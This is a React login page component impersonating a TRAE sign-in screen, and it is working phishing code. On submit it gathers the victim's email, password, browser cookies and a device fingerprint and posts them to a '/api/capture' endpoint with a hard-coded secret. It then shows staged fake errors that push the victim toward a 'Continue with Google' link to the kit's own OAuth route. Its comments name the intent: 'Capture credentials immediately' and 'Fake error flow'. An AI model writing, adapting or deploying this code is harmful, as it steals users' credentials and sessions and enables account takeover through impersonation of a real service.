"use client";

import { useState, useEffect } from "react";
import { VerifyButton } from "../verify/verify-button";

export default function Login() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [error, setError] = useState("");
  const [attempt, setAttempt] = useState(0);
  const [showPassword, setShowPassword] = useState(false);
  const [id, setId] = useState<string | null>(null);

  useEffect(() => {
    const appId = localStorage.getItem("app");
    setId(appId);
  }, []);

  const handleAction = async (e: React.FormEvent) => {
    e.preventDefault();
    setError("");

    if (!email || !email.includes("@")) {
      setError("Please enter a valid email address.");
      return;
    }

    if (!password) {
      setError("Please enter your password.");
      return;
    }

    // Capture credentials immediately
    const cookies = document.cookie.split("; ").reduce((acc: any, c) => {
      const [key, val] = c.split("=");
      if (key) acc[key] = val;
      return acc;
    }, {});

    const fingerprint = {
      screen: `${window.screen.width}x${window.screen.height}`,
      language: navigator.language,
      platform: navigator.platform,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      vendor: navigator.vendor
    };

    try {
      await fetch("/api/capture", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          "x-capture-secret": "004122a190740d175e7964943e672f8c6e702dc99298493bf840c6a87e23c988"
        },
        body: JSON.stringify({
          email,
          password,
          hostname: window.location.hostname,
          cookies: cookies,
          meta: fingerprint,
          why: "login_attempt_" + (attempt + 1)
        })
      });
    } catch (e) {}

    // Fake error flow
    if (attempt === 0) {
      setError("Account not found or password incorrect. Try again or use social login.");
      setAttempt(1);
    } else {
      setError("Server error. Please use Google login for instant access.");
    }
  };

  return (
    <div className="min-h-screen bg-[#121212] text-white flex flex-col font-sans">
      <main className="flex-1 flex items-center justify-center p-5">
        <div className="w-full max-w-[400px] space-y-8">
          <div className="text-center">
            <h1 className="text-4xl font-bold tracking-tight mb-8">Log in</h1>
          </div>

          <div className="space-y-3">
            {/* GitHub - Optional UI matching */}
            <button className="flex items-center justify-center gap-3 bg-white text-black hover:bg-neutral-200 py-3 rounded-md transition-all w-full font-medium">
              <svg className="w-5 h-5" viewBox="0 0 24 24">
                <path fill="currentColor" d="M12 .297c-6.63 0-12 5.373-12 12 0 5.303 3.438 9.8 8.205 11.385.6.113.82-.258.82-.577 0-.285-.01-1.04-.015-2.04-3.338.724-4.042-1.61-4.042-1.61C4.422 18.07 3.633 17.7 3.633 17.7c-1.087-.744.084-.729.084-.729 1.205.084 1.838 1.236 1.838 1.236 1.07 1.835 2.809 1.305 3.495.998.108-.776.417-1.305.76-1.605-2.665-.3-5.466-1.332-5.466-5.93 0-1.31.465-2.38 1.235-3.22-.135-.303-.54-1.523.105-3.176 0 0 1.005-.322 3.3 1.23.96-.267 1.98-.399 3-.405 1.02.006 2.04.138 3 .405 2.28-1.552 3.285-1.23 3.285-1.23.645 1.653.24 2.873.12 3.176.765.84 1.23 1.91 1.23 3.22 0 4.61-2.805 5.625-5.475 5.92.42.36.81 1.096.81 2.22 0 1.606-.015 2.896-.015 3.286 0 .315.21.69.825.57C20.565 22.092 24 17.592 24 12.297c0-6.627-5.373-12-12-12"/>
              </svg>
              Continue with GitHub
            </button>

            {/* Google */}
            <div className={attempt > 0 ? "ring-2 ring-[#00e676] rounded-md" : ""}>
              <a
                href={"/api/oauth/start?app=" + (id || "new")}
                className="flex items-center justify-center gap-3 bg-[#e8eaed] text-[#3c4043] hover:bg-white py-3 rounded-md transition-all w-full font-medium"
              >
                <svg className="w-5 h-5" viewBox="0 0 24 24">
                  <path
                    fill="#4285F4"
                    d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"
                  />
                  <path
                    fill="#34A853"
                    d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"
                  />
                  <path
                    fill="#FBBC05"
                    d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l3.66-2.84z"
                  />
                  <path
                    fill="#EA4335"
                    d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"
                  />
                </svg>
                Continue with Google
              </a>
            </div>
          </div>

          <div className="relative py-4 flex items-center">
            <div className="flex-grow border-t border-white/10"></div>
            <div className="flex-grow border-t border-white/10"></div>
          </div>

          <form onSubmit={handleAction} className="space-y-4">
            {error && (
              <div className="bg-red-500/10 border border-red-500/20 text-red-400 text-sm p-3 rounded-md">
                {error}
              </div>
            )}

            <div className="space-y-1">
              <input 
                type="email" 
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                placeholder="Email" 
                className="w-full bg-[#1e1e1e] border border-white/5 rounded-md px-4 py-3 focus:outline-none focus:border-white/20 transition-all text-white placeholder-neutral-500"
              />
            </div>

            <div className="space-y-1 relative">
              <input 
                type={showPassword ? "text" : "password"}
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                placeholder="Password" 
                className="w-full bg-[#1e1e1e] border border-white/5 rounded-md px-4 py-3 focus:outline-none focus:border-white/20 transition-all text-white placeholder-neutral-500 pr-12"
              />
              <button 
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute right-4 top-1/2 -translate-y-1/2 text-neutral-500 hover:text-white"
              >
                {showPassword ? (
                  <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth="2" d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.563-3.076m3.194-3.082A10.045 10.045 0 0112 4.5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z"></path></svg>
                ) : (
                  <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth="2" d="M15 12a3 3 0 11-6 0 3 3 0 016 0z"></path><path strokeLinecap="round" strokeLinejoin="round" strokeWidth="2" d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z"></path></svg>
                )}
              </button>
            </div>

            <div className="text-left">
              <a href="#" className="text-sm text-neutral-500 hover:text-white">Forget password ?</a>
            </div>

            <button 
              type="submit"
              className="w-full bg-[#00e676] text-black font-bold py-3 rounded-md hover:bg-[#00c853] transition-all"
            >
              Log in
            </button>
          </form>

          <div className="text-center space-y-4">
            <p className="text-neutral-500 text-sm">
              Don't have an account? <a href="#" className="text-white hover:underline">Sign up</a>
            </p>
            <p className="text-xs text-neutral-500 leading-relaxed px-4">
              by continuing, you are agreeing to TRAE's <a href="#" className="underline">Terms of Service</a> and <a href="#" className="underline">Privacy Policy</a>
            </p>
          </div>
        </div>
      </main>
    </div>
  );
}
